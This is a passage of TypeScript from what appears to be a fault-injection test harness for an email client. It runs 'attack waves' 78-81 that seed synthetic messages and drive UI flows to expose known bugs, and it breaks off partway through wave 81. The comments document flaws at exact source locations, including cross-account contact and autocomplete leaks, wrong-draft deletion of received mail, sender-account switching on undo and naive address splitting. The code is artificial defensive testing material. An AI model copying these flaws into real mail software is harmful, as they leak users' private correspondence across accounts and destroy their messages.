 * Wave 78: Live UI Settings -> Mailbox -> People (ContactEditor & SubscriptionManager)
 * & Cross-Account Composer Autocomplete Leak.
 *
 * Targets:
 *  1. `src/services/db/contacts.ts:56-86` (`syncContactsFromMessages`):
 *     - Excludes only `label_id = 'SPAM'`, omitting `TRASH` -> trashed senders leak into `contacts`.
 *     - Harvests senders from ALL accounts into the global unscoped `contacts` table -> opening
 *       Settings -> Mailbox -> People copies Account A's private & trashed senders into `contacts`,
 *       which `ContactEditor` displays for Account B and `searchRecipientSuggestions()`
 *       (`src/services/db/recipientIndex.ts:583-606`) merges into Account B's Composer `To:` autocomplete!
 *  2. `src/services/unsubscribe/unsubscribeManager.ts:202-220` (`getSubscriptions`):
 *     - Queries `messages WHERE account_id = $1 AND list_unsubscribe IS NOT NULL` without excluding
 *       `TRASH` or `SPAM` threads -> trashed and spam/phishing newsletters leak into Settings -> People -> Subscriptions.
 */
async function runWave78UiSettingsPeopleAndAutocompleteLeak(manifest: ChaosManifest): Promise<void> {
  console.log("[attacker] WAVE 78: Live UI Settings -> People (Contacts + Subscriptions) & Cross-Account Autocomplete Leak");
  const ep = manifest.endpoints;
  const mailAccounts = manifest.mailboxes.filter((mb) => mb.providerKind !== "caldav");
  if (mailAccounts.length < 2) {
    console.log("[attacker]   Wave 78 skipped: need at least 2 mail accounts");
    return;
  }

  // Prefer Gmail as accountA (parses List-Unsubscribe reliably via Gmail API) and a different account as accountB
  const accountA = mailAccounts.find((m) => m.providerKind === "gmail") ?? mailAccounts[0]!;
  const accountB =
    mailAccounts.find((m) => m.accountId !== accountA.accountId && m.providerKind === "msgraph") ??
    mailAccounts.find((m) => m.accountId !== accountA.accountId)!;

  const ts = Date.now();
  const token = `w78tok${ts}`;
  const legitSenderEmail = `w78legit-${token}@acct-a-only.test`;
  const trashedSenderEmail = `w78trashed-${token}@acct-a-trash.test`;
  const spamSenderEmail = `w78spam-${token}@acct-a-spam.test`;

  const legitSubject = `W78-Legit-News-${ts}`;
  const trashedSubject = `W78-Trashed-News-${ts}`;
  const spamSubject = `W78-Spam-News-${ts}`;

  await safeAttack("wave78-inject-a", accountA.accountId, `${accountA.providerKind}-inject-people-msgs`, async () => {
    const msgs = [
      {
        from: `W78 Legit News <${legitSenderEmail}>`,
        subject: legitSubject,
        date: new Date(ts - 90_000),
        msgId: `<w78-legit-${ts}@acct-a-only.test>`,
        unsub: `<https://w78-legit.test/unsub-${ts}>`,
        body: `Legitimate Wave 78 newsletter for ${accountA.email}.`,
      },
      {
        from: `W78 Trashed Sender <${trashedSenderEmail}>`,
        subject: trashedSubject,
        date: new Date(ts - 60_000),
        msgId: `<w78-trashed-${ts}@acct-a-trash.test>`,
        unsub: `<https://w78-trash.test/unsub-${ts}>`,
        body: `Wave 78 newsletter that will be trashed by ${accountA.email}.`,
      },
      {
        from: `W78 Spam Phisher <${spamSenderEmail}>`,
        subject: spamSubject,
        date: new Date(ts - 30_000),
        msgId: `<w78-spam-${ts}@acct-a-spam.test>`,
        unsub: `<https://w78-spam.test/unsub-${ts}>`,
        body: `Wave 78 spam/phishing message with List-Unsubscribe for ${accountA.email}.`,
      },
    ];

    for (const m of msgs) {
      const raw = buildMimeMessage({
        from: m.from,
        to: [accountA.email],
        subject: m.subject,
        date: m.date,
        messageId: m.msgId,
        textBody: m.body,
        extraHeaders: [
          { name: "List-Unsubscribe", value: m.unsub },
          { name: "List-Unsubscribe-Post", value: "List-Unsubscribe=One-Click" },
        ],
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: accountA.providerKind,
        email: accountA.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
    }
    return `injected 3 List-Unsubscribe messages into ${accountA.accountId}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  await safeAttack("wave78-settings-people-leak", accountA.accountId, "settings-people-and-autocomplete-leak", async () => {
    const res = await adminFaultJson<{
      ok: boolean;
      sqliteTrashedLabels: string[];
      sqliteSpamLabels: string[];
      legitInContactsA: boolean;
      trashedInContactsA: boolean;
      spamInContactsA: boolean;
      legitInSubscriptionsA: boolean;
      trashedInSubscriptionsA: boolean;
      spamInSubscriptionsA: boolean;
      acctALegitInContactsB: boolean;
      acctATrashedInContactsB: boolean;
      acctALegitInAutocompleteB: boolean;
      acctATrashedInAutocompleteB: boolean;
      error?: string;
    }>(ep.adminUrl, "/fault/ui-settings-people-autocomplete-leak", {
      accountAId: accountA.accountId,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBEmail: accountB.email,
      token,
      legitSenderEmail,
      trashedSenderEmail,
      spamSenderEmail,
      legitSubject,
      trashedSubject,
      spamSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-settings-people-autocomplete-leak", {
      accountAId: accountA.accountId,
      accountAProviderKind: accountA.providerKind,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBProviderKind: accountB.providerKind,
      accountBEmail: accountB.email,
      legitSenderEmail,
      trashedSenderEmail,
      spamSenderEmail,
      legitSubject,
      trashedSubject,
      spamSubject,
      uiOk: res.ok,
      uiError: res.error,
      sqliteTrashedLabels: res.sqliteTrashedLabels,
      sqliteSpamLabels: res.sqliteSpamLabels,
      legitInContactsA: res.legitInContactsA,
      trashedInContactsA: res.trashedInContactsA,
      spamInContactsA: res.spamInContactsA,
      legitInSubscriptionsA: res.legitInSubscriptionsA,
      trashedInSubscriptionsA: res.trashedInSubscriptionsA,
      spamInSubscriptionsA: res.spamInSubscriptionsA,
      acctALegitInContactsB: res.acctALegitInContactsB,
      acctATrashedInContactsB: res.acctATrashedInContactsB,
      acctALegitInAutocompleteB: res.acctALegitInAutocompleteB,
      acctATrashedInAutocompleteB: res.acctATrashedInAutocompleteB,
    });

    return `ok=${res.ok} A_contacts=(legit=${res.legitInContactsA},trash=${res.trashedInContactsA},spam=${res.spamInContactsA}) A_subs=(legit=${res.legitInSubscriptionsA},trash=${res.trashedInSubscriptionsA},spam=${res.spamInSubscriptionsA}) B_contacts=(legit=${res.acctALegitInContactsB},trash=${res.acctATrashedInContactsB}) B_autocomplete=(legit=${res.acctALegitInAutocompleteB},trash=${res.acctATrashedInAutocompleteB})${res.error ? ` err=${res.error}` : ""}`;
  });

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 79: Reply-Draft Thread Click Hijacking & Newer-Reply Data Loss on Draft Resume/Discard.
 *
 * Targets three coupled bugs:
 *  1. `src/components/layout/EmailList.tsx:252` (`if (activeLabel === "drafts" || thread.labelIds.includes("DRAFT"))`)
 *     and `src/components/layout/UnifiedMailbox.tsx:273` (`if (selectedThread.labelIds.includes("DRAFT"))`)
 *     hijack clicks on INBOX conversations that contain a reply draft into `openThreadDraft()`,
 *     preventing the user from opening the conversation in `ThreadView`.
 *  2. `src/services/draft/openThreadDraft.ts:16` blindly picks `const draft = messages[messages.length - 1]`
 *     instead of finding the actual draft message! When a newer reply arrives in INBOX after the user saved
 *     a reply draft, `openThreadDraft()` loads the NEWER RECEIVED INBOX MESSAGE into Composer and sets
 *     `draftId` / `draftMessageId` to the received INBOX message's ID.
 *  3. When the user clicks Discard Draft in Composer (`src/components/composer/Composer.tsx:386-394`),
 *     `deleteDraftAction()` calls `provider.deleteDraft(followup.id)` — permanently deleting the received
 *     INBOX follow-up on the MS Graph / EWS server! — and `deleteStoredDraft()` wipes it from local SQLite
 *     while leaving the actual draft orphaned!
 */
async function runWave79UiReplyDraftFollowupDataLoss(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 79: Reply-Draft Thread Click Hijacking & Newer-Reply Data Loss ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["msgraph", "gmail"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const originalSubject = `Wave79Thread-${mb.accountId}-${tag}`;
    const draftSubject = `Re: ${originalSubject}`;
    const followupSubject = `Re: ${originalSubject}`;
    const originalMessageId = `<wave79-orig-${mb.accountId}-${tag}@wave79.test>`;
    const draftMessageId = `<wave79-draft-${mb.accountId}-${tag}@wave79.test>`;
    const followupMessageId = `<wave79-followup-${mb.accountId}-${tag}@wave79.test>`;
    const draftMarker = `WAVE79-WIP-DRAFT-${mb.accountId}-${tag}`;
    const followupMarker = `WAVE79-NEW-INBOX-FOLLOWUP-${mb.accountId}-${tag}`;
    return {
      mb,
      originalSubject,
      draftSubject,
      followupSubject,
      originalMessageId,
      draftMessageId,
      followupMessageId,
      draftMarker,
      followupMarker,
    };
  });

  // Also seed a separate 2-message INBOX+DRAFT thread on Gmail for testing Unified Mailbox -> Inbox click hijacking
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const unifiedSubject = `Wave79UnifiedInboxDraft-${tag}`;
  const unifiedOrigMsgId = `<wave79-unified-orig-${tag}@wave79.test>`;
  const unifiedDraftMsgId = `<wave79-unified-draft-${tag}@wave79.test>`;

  // Phase 1: Seed 3-message threads (orig INBOX T-120s -> reply draft T-60s -> newer INBOX follow-up T-5s)
  for (const plan of plans) {
    const {
      mb,
      originalSubject,
      draftSubject,
      followupSubject,
      originalMessageId,
      draftMessageId,
      followupMessageId,
      draftMarker,
      followupMarker,
    } = plan;
    await safeAttack("wave79-reply-draft-followup", mb.accountId, `${mb.providerKind}-seed-3msg-thread`, async () => {
      const origRaw = buildMimeMessage({
        from: `Alice Colleague <alice-${mb.accountId}@wave79.test>`,
        to: [mb.email],
        subject: originalSubject,
        date: new Date(now - 120_000),
        messageId: originalMessageId,
        textBody: `Original received INBOX message for ${mb.accountId} (${tag}).`,
      });
      const draftRaw = buildMimeMessage({
        from: mb.email,
        to: [`alice-${mb.accountId}@wave79.test`],
        subject: draftSubject,
        date: new Date(now - 60_000),
        messageId: draftMessageId,
        inReplyTo: originalMessageId,
        references: [originalMessageId],
        textBody: `My unfinished reply draft: ${draftMarker}`,
      });
      const followupRaw = buildMimeMessage({
        from: `Alice Colleague <alice-${mb.accountId}@wave79.test>`,
        to: [mb.email],
        subject: followupSubject,
        date: new Date(now - 5_000),
        messageId: followupMessageId,
        inReplyTo: originalMessageId,
        references: [originalMessageId],
        textBody: `CRITICAL NEW INBOX REPLY FROM ALICE: ${followupMarker}`,
      });

      const injected = await adminFaultJson<{ ok: boolean; gmailThreadId?: string }>(
        ep.adminUrl,
        "/fault/inject-reply-draft-followup-thread",
        {
          providerKind: mb.providerKind,
          email: mb.email,
          originalRawBase64: origRaw.toString("base64"),
          draftRawBase64: draftRaw.toString("base64"),
          followupRawBase64: followupRaw.toString("base64"),
        },
      );

      if (mb.providerKind === "gmail") {
        if (!injected.gmailThreadId) {
          throw new Error("Gmail inject-reply-draft-followup-thread did not return gmailThreadId");
        }
        const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({
            message: {
              raw: draftRaw.toString("base64url"),
              threadId: injected.gmailThreadId,
            },
          }),
        });
        if (!res.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${res.status}`);
      }

      return `orig=${originalSubject}, draft=${draftMarker}, followup=${followupMarker}`;
    });
  }

  if (gmailMb) {
    await safeAttack("wave79-reply-draft-followup", gmailMb.accountId, "gmail-seed-unified-inbox-draft", async () => {
      const origRaw = buildMimeMessage({
        from: `Bob Unified <bob-unified@wave79.test>`,
        to: [gmailMb.email],
        subject: unifiedSubject,
        date: new Date(now - 90_000),
        messageId: unifiedOrigMsgId,
        textBody: `Unified Inbox conversation with an unfinished reply draft (${tag}).`,
      });
      const draftRaw = buildMimeMessage({
        from: gmailMb.email,
        to: [`bob-unified@wave79.test`],
        subject: `Re: ${unifiedSubject}`,
        date: new Date(now - 30_000),
        messageId: unifiedDraftMsgId,
        inReplyTo: unifiedOrigMsgId,
        references: [unifiedOrigMsgId],
        textBody: `Unified reply draft WIP (${tag}).`,
      });
      const injected = await adminFaultJson<{ ok: boolean; gmailThreadId?: string }>(
        ep.adminUrl,
        "/fault/inject-reply-draft-thread",
        {
          providerKind: "gmail",
          email: gmailMb.email,
          originalRawBase64: origRaw.toString("base64"),
          draftRawBase64: draftRaw.toString("base64"),
        },
      );
      if (injected.gmailThreadId) {
        const res = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
          method: "POST",
          headers: { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" },
          body: JSON.stringify({
            message: {
              raw: draftRaw.toString("base64url"),
              threadId: injected.gmailThreadId,
            },
          }),
        });
        if (!res.ok) throw new Error(`Gmail POST /drafts (unified) failed: HTTP ${res.status}`);
      }
      return `unifiedSubject=${unifiedSubject}`;
    });
  }

  // Phase 2: Trigger sync so SuiteMail ingests all seeded threads
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // Phase 3: Exercise Unified Mailbox -> Inbox click on the 2-message INBOX+DRAFT thread first
  let unifiedResult: {
    ok: boolean;
    error?: string;
    unifiedInboxClickOpenedComposer: boolean;
    unifiedInboxClickOpenedThreadView: boolean;
  } | null = null;
  if (gmailMb) {
    await safeAttack("wave79-reply-draft-followup", gmailMb.accountId, "unified-inbox-click-draft-thread", async () => {
      unifiedResult = await adminFaultJson<{
        ok: boolean;
        error?: string;
        unifiedInboxClickOpenedComposer: boolean;
        unifiedInboxClickOpenedThreadView: boolean;
      }>(ep.adminUrl, "/fault/ui-wave79-unified-inbox-draft-click", {
        activeEmail: gmailMb.email,
        subject: unifiedSubject,
      });
      return `ok=${unifiedResult.ok} openedComposer=${unifiedResult.unifiedInboxClickOpenedComposer} openedThreadView=${unifiedResult.unifiedInboxClickOpenedThreadView}${unifiedResult.error ? ` err=${unifiedResult.error}` : ""}`;
    });
  }

  // Phase 4: For each target provider, click INBOX thread, inspect Composer body, and Discard Draft
  for (const plan of plans) {
    const {
      mb,
      originalSubject,
      draftSubject,
      followupSubject,
      draftMarker,
      followupMarker,
    } = plan;
    await safeAttack("wave79-reply-draft-followup", mb.accountId, `${mb.providerKind}-ui-inbox-click-and-discard`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        inboxClickOpenedComposer: boolean;
        inboxClickOpenedThreadView: boolean;
        composerLoadedFollowupBody: boolean;
        composerLoadedDraftBody: boolean;
        discardedViaUi: boolean;
      }>(ep.adminUrl, "/fault/ui-wave79-reply-draft-followup", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        originalSubject,
        draftMarker,
        followupMarker,
      });

      const attachUnified = mb.providerKind === "gmail" && unifiedResult !== null;
      await adminFault(ep.adminUrl, "/fault/record-ui-wave79-reply-draft-followup", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        originalSubject,
        draftSubject,
        followupSubject,
        draftMarker,
        followupMarker,
        uiOk: res.ok,
        uiError: res.error,
        inboxClickOpenedComposer: res.inboxClickOpenedComposer,
        inboxClickOpenedThreadView: res.inboxClickOpenedThreadView,
        composerLoadedFollowupBody: res.composerLoadedFollowupBody,
        composerLoadedDraftBody: res.composerLoadedDraftBody,
        discardedViaUi: res.discardedViaUi,
        ...(attachUnified
          ? {
              unifiedChecked: true,
              unifiedInboxClickOpenedComposer: unifiedResult!.unifiedInboxClickOpenedComposer,
              unifiedInboxClickOpenedThreadView: unifiedResult!.unifiedInboxClickOpenedThreadView,
            }
          : {}),
      });

      return `ok=${res.ok} inboxHijacked=${res.inboxClickOpenedComposer} loadedFollowup=${res.composerLoadedFollowupBody} loadedDraft=${res.composerLoadedDraftBody} discarded=${res.discardedViaUi}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Phase 5: Sync after discards so post-chaos oracle sees settled state
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 80: Scheduled Send Undo Toast Cross-Account Leak / Attachment & Quote Data Loss +
 * Scheduled Reply RFC 5322 Threading & Quoted-Comma Recipient Corruption.
 *
 * Targets:
 *  1) `src/components/composer/Composer.tsx:741-759` + `src/components/composer/ScheduledSendToast.tsx:30-58`:
 *     `handleSchedule` stores `savedDraft` on `scheduledToast` WITHOUT `accountId`, `fromEmail`,
 *     `attachments`, `quotedHtml`, or `mode`. Clicking Undo on `ScheduledSendToast` after scheduling
 *     a forward of Account B's attachment-bearing thread from Unified Mailbox:
 *       - drops `accountId` -> silently switches `From` to the sidebar's `activeAccountId` (Account A),
 *         leaking Account B's message out via Account A!
 *       - permanently drops all attachments!
 *       - permanently drops the forwarded quoted message!
 *  2) `src/components/composer/Composer.tsx:713-729` + `src/services/snooze/scheduledSendManager.ts:54-82`:
 *     - `handleSchedule` persists raw internal `state.inReplyToMessageId` (not RFC 5322 `Message-ID`),
 *       and `buildScheduledRawMime` writes it verbatim into `In-Reply-To:` while omitting `References:`.
 *     - `splitAddresses` in `scheduledSendManager.ts:54-55` uses naive `.split(",")`, corrupting
 *       quoted-comma display names like `"Smith, Bob" <bob@wave80.test>`.
 */
async function runWave80UiScheduledSendUndoAndReplyFidelity(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now().toString(36).slice(-6);

  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!gmailMb || !imapMb) return;

  // --- Part A seed: attachment-bearing message in IMAP (Account B) ---
  const undoSubject = `Wave80 Unified Forward Source ${tag}`;
  const undoAttachmentName = `wave80-secret-${tag}.txt`;
  const undoAttachmentPayload = `WAVE80_ATTACHMENT_PAYLOAD_${tag}`;
  const undoQuoteMarker = `WAVE80_QUOTE_MARKER_${tag}`;
  const undoBodyToken = `WAVE80_UNDO_BODY_${tag}`;
  const undoToEmail = `recipient-${tag}@wave80.test`;

  await safeAttack("wave80-scheduled-send-fidelity", imapMb.accountId, "imap-seed-forward-source", async () => {
    const raw = buildMimeMessage({
      from: `Partner Ops <ops-${tag}@wave80.test>`,
      to: [imapMb.email],
      subject: undoSubject,
      date: new Date(),
      messageId: `<wave80-fwd-src-${tag}@wave80.test>`,
      textBody: `Confidential IMAP message to forward (${undoQuoteMarker}).`,
      attachments: [
        {
          filename: undoAttachmentName,
          contentType: "text/plain",
          content: Buffer.from(undoAttachmentPayload, "utf8"),
          isInline: false,
        },
      ],
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: imapMb.providerKind,
      email: imapMb.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `subject=${undoSubject}, attachment=${undoAttachmentName}`;
  });

  // --- Part B seed: parent message in Gmail with RFC 5322 Message-ID & quoted-comma CC ---
  const schedSubject = `Wave80 Scheduled Reply Target ${tag}`;
  const schedParentMessageId = `<wave80-parent-${gmailMb.accountId}-${tag}@wave80.test>`;
  const schedQuotedRecipientEmail = `bob-comma-${tag}@wave80.test`;
  const schedBodyToken = `WAVE80_SCHED_REPLY_${tag}`;

  await safeAttack("wave80-scheduled-send-fidelity", gmailMb.accountId, "gmail-seed-reply-parent", async () => {
    const raw = buildMimeMessage({
      from: `"Doe, Jane" <jane-${tag}@wave80.test>`,
      to: [gmailMb.email],
      cc: [`"Smith, Bob" <${schedQuotedRecipientEmail}>`],
      subject: schedSubject,
      date: new Date(),
      messageId: schedParentMessageId,
      textBody: `Please reply-all on a schedule to preserve threading (${tag}).`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `subject=${schedSubject}, parentMsgId=${schedParentMessageId}`;
  });

  // Sync both seeded messages
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  // --- Execute Part A: Unified Mailbox -> Forward IMAP thread -> Schedule -> Undo -> Send ---
  let undoRes: {
    ok: boolean;
    error?: string;
    attachmentBeforeSchedule: boolean;
    quoteBeforeSchedule: boolean;
    attachmentAfterUndo: boolean;
    quoteAfterUndo: boolean;
  } = {
    ok: false,
    error: "not executed",
    attachmentBeforeSchedule: false,
    quoteBeforeSchedule: false,
    attachmentAfterUndo: false,
    quoteAfterUndo: false,
  };

  await safeAttack("wave80-scheduled-send-fidelity", imapMb.accountId, "ui-unified-scheduled-forward-undo", async () => {
    undoRes = await adminFaultJson<typeof undoRes>(
      ep.adminUrl,
      "/fault/ui-wave80-unified-scheduled-forward-undo",
      {
        activeEmail: gmailMb.email,
        targetEmail: imapMb.email,
        subject: undoSubject,
        attachmentName: undoAttachmentName,
        quoteMarker: undoQuoteMarker,
        toEmail: undoToEmail,
        bodyToken: undoBodyToken,
      },
    );
    return `ok=${undoRes.ok} attBefore=${undoRes.attachmentBeforeSchedule} attAfter=${undoRes.attachmentAfterUndo} quoteBefore=${undoRes.quoteBeforeSchedule} quoteAfter=${undoRes.quoteAfterUndo}${undoRes.error ? ` err=${undoRes.error}` : ""}`;
  });

  // --- Execute Part B: Gmail Inbox -> Right-click Reply All -> Schedule -> Make Due & Deliver ---
  let schedUiRes: { ok: boolean; scheduledId?: string; error?: string } = {
    ok: false,
    error: "not executed",
  };
  let schedStatus = "unknown";

  await safeAttack("wave80-scheduled-send-fidelity", gmailMb.accountId, "ui-scheduled-reply-all", async () => {
    schedUiRes = await adminFaultJson<typeof schedUiRes>(ep.adminUrl, "/fault/ui-wave80-scheduled-reply", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      subject: schedSubject,
      bodyToken: schedBodyToken,
    });
    return `ok=${schedUiRes.ok} scheduledId=${schedUiRes.scheduledId ?? "none"}${schedUiRes.error ? ` err=${schedUiRes.error}` : ""}`;
  });

  if (schedUiRes.ok && schedUiRes.scheduledId) {
    await safeAttack("wave80-scheduled-send-fidelity", gmailMb.accountId, "make-scheduled-reply-due", async () => {
      const dueRes = await adminFaultJson<{
        ok: boolean;
        statuses: Record<string, string>;
        error?: string;
      }>(ep.adminUrl, "/fault/make-scheduled-emails-due", {
        scheduledIds: [schedUiRes.scheduledId!],
      });
      schedStatus = dueRes.statuses?.[schedUiRes.scheduledId!] ?? "missing";
      return `ok=${dueRes.ok} status=${schedStatus}${dueRes.error ? ` err=${dueRes.error}` : ""}`;
    });
  }

  // Record expectations for post-chaos wire-level & DB verification
  await adminFault(ep.adminUrl, "/fault/record-ui-wave80-scheduled-send", {
    undoActiveAccountId: gmailMb.accountId,
    undoActiveEmail: gmailMb.email,
    undoTargetAccountId: imapMb.accountId,
    undoTargetProviderKind: imapMb.providerKind,
    undoTargetEmail: imapMb.email,
    undoSubject,
    undoAttachmentName,
    undoQuoteMarker,
    undoBodyToken,
    undoUiOk: undoRes.ok,
    undoUiError: undoRes.error,
    undoAttachmentBeforeSchedule: undoRes.attachmentBeforeSchedule,
    undoQuoteBeforeSchedule: undoRes.quoteBeforeSchedule,
    undoAttachmentAfterUndo: undoRes.attachmentAfterUndo,
    undoQuoteAfterUndo: undoRes.quoteAfterUndo,
    schedAccountId: gmailMb.accountId,
    schedProviderKind: gmailMb.providerKind,
    schedEmail: gmailMb.email,
    schedParentMessageId,
    schedQuotedRecipientEmail,
    schedBodyToken,
    schedUiOk: schedUiRes.ok,
    schedUiError: schedUiRes.error,
    schedStatus,
  });

  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 81: InlineReply Undo Send Permanent Data Loss & Overlapping Composer->InlineReply
 * Cross-Send Undo Corruption.
 *
 * Targets two bugs in `src/components/email/InlineReply.tsx` (lines 275-313) & `UndoSendToast.tsx`:
 *   - Part A: Sending an InlineReply arms the 5s UndoSendToast (`setUndoSendVisible(true)` +
 *     `setUndoSendTimer(timer)`) and immediately wipes `editor.commands.setContent("")` +
 *     `setMode(null)` WITHOUT ever calling `setUndoSendRestore(...)`. Clicking "Undo" cancels
 *     the send timer, restores nothing, and permanently destroys the user's composed reply text.
 *   - Part B: Sending Email #1 via Composer (which sets `undoSendTimer = timer1` and
 *     `undoSendRestore = restoreEmail1`) and then immediately sending Email #2 via InlineReply
 *     within the 5s undo window overwrites `undoSendTimer` with `timer2` without clearing/flushing
 *     `timer1` and without updating/clearing `undoSendRestore`. Clicking "Undo" cancels `timer2`
 *     (permanently losing Email #2's text) AND invokes `restoreEmail1()` (reopening Email #1's
 *     Composer as if undone) while the orphaned `timer1` STILL FIRES and delivers Email #1 to
 *     the server!
 */
async function runWave81UiInlineReplyUndoSendDataLoss(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  if (!gmailMb) return;

  const tag = `${Date.now().toString(36)}-${Math.random().toString(36).slice(2, 6)}`;
  const standaloneSubject = `Wave81 Inline Reply Target ${tag}`;
  const standaloneReplyToken = `WAVE81_STANDALONE_REPLY_${tag}`;
  const overlapSubject = `Wave81 Overlap Reply Target ${tag}`;
  const composerTo = `composer-target-${tag}@wave81.test`;
  const composerSubject = `Wave81 Composer First ${tag}`;
  const composerBodyToken = `WAVE81_COMPOSER_FIRST_${tag}`;
  const overlapReplyToken = `WAVE81_OVERLAP_REPLY_${tag}`;

  await safeAttack("wave81-inline-reply-undo-send", gmailMb.accountId, "gmail-seed-standalone-target", async () => {
    const raw = buildMimeMessage({
      from: `Partner Alpha <alpha-${tag}@wave81.test>`,
      to: [gmailMb.email],
      subject: standaloneSubject,
      date: new Date(),
      messageId: `<wave81-standalone-${tag}@wave81.test>`,
      textBody: `Please send an inline reply and test Undo Send (${tag}).`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `subject=${standaloneSubject}`;
  });

  await safeAttack("wave81-inline-reply-undo-send", gmailMb.accountId, "gmail-seed-overlap-target", async () => {
    const raw = buildMimeMessage({
      from: `Partner Beta <beta-${tag}@wave81.test>`,
      to: [gmailMb.email],
      subject: overlapSubject,
      date: new Date(),
      messageId: `<wave81-overlap-${tag}@wave81.test>`,
      textBody: `Thread for overlapping Composer -> InlineReply Undo Send test (${tag}).`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `subject=${overlapSubject}`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4500));

  let uiRes: {
    standaloneUiOk: boolean;
    standaloneUiError?: string;
    standaloneUndoClicked: boolean;
    standaloneRecoveredInInline: boolean;
    standaloneRecoveredInComposer: boolean;
    overlapUiOk: boolean;
    overlapUiError?: string;
    overlapUndoClicked: boolean;
    overlapReplyRecovered: boolean;
    staleComposerRestored: boolean;
  } = {
    standaloneUiOk: false,
    standaloneUiError: "not executed",
    standaloneUndoClicked: false,
    standaloneRecoveredInInline: false,
    standaloneRecoveredInComposer: false,
    overlapUiOk: false,
    overlapUiError: "not executed",
    overlapUndoClicked: false,
    overlapReplyRecovered: false,
    staleComposerRestored: false,
  };

  await safeAttack("wave81-inline-reply-undo-send", gmailMb.accountId, "ui-inline-reply-undo-send", async () => {
    uiRes = await adminFaultJson<typeof uiRes>(ep.adminUrl, "/fault/ui-wave81-inline-reply-undo-send", {
      accountId: gmailMb.accountId,
      email: gmailMb.email,
      standaloneSubject,
      standaloneReplyToken,
      overlapSubject,
      composerTo,
      composerSubject,
      composerBodyToken,
      overlapReplyToken,
    });
    return `partA(ok=${uiRes.standaloneUiOk}, undo=${uiRes.standaloneUndoClicked}, recInline=${uiRes.standaloneRecoveredInInline}, recComposer=${uiRes.standaloneRecoveredInComposer}) partB(ok=${uiRes.overlapUiOk}, undo=${uiRes.overlapUndoClicked}, recOverlap=${uiRes.overlapReplyRecovered}, staleComposer=${uiRes.staleComposerRestored})${uiRes.standaloneUiError ? ` errA=${uiRes.standaloneUiError}` : ""}${uiRes.overlapUiError ? ` errB=${uiRes.overlapUiError}` : ""}`;
  });

  await adminFault(ep.adminUrl, "/fault/record-ui-wave81-inline-reply-undo-send", {
    accountId: gmailMb.accountId,
    providerKind: gmailMb.providerKind,
    email: gmailMb.email,
    standaloneSubject,
    standaloneReplyToken,
    standaloneUiOk: uiRes.standaloneUiOk,
    standaloneUiError: uiRes.standaloneUiError,
    standaloneUndoClicked: uiRes.standaloneUndoClicked,
    standaloneRecoveredInInline: uiRes.standaloneRecoveredInInline,
    standaloneRecoveredInComposer: uiRes.standaloneRecoveredInComposer,
    overlapSubject,
    composerSubject,
    composerBodyToken,
    overlapReplyToken,
    overlapUiOk: uiRes.overlapUiOk,
    overlapUiError: uiRes.overlapUiError,
    overlapUndoClicked: uiRes.overlapUndoClicked,
    overlapReplyRecovered: uiRes.overlapReplyRecovered,
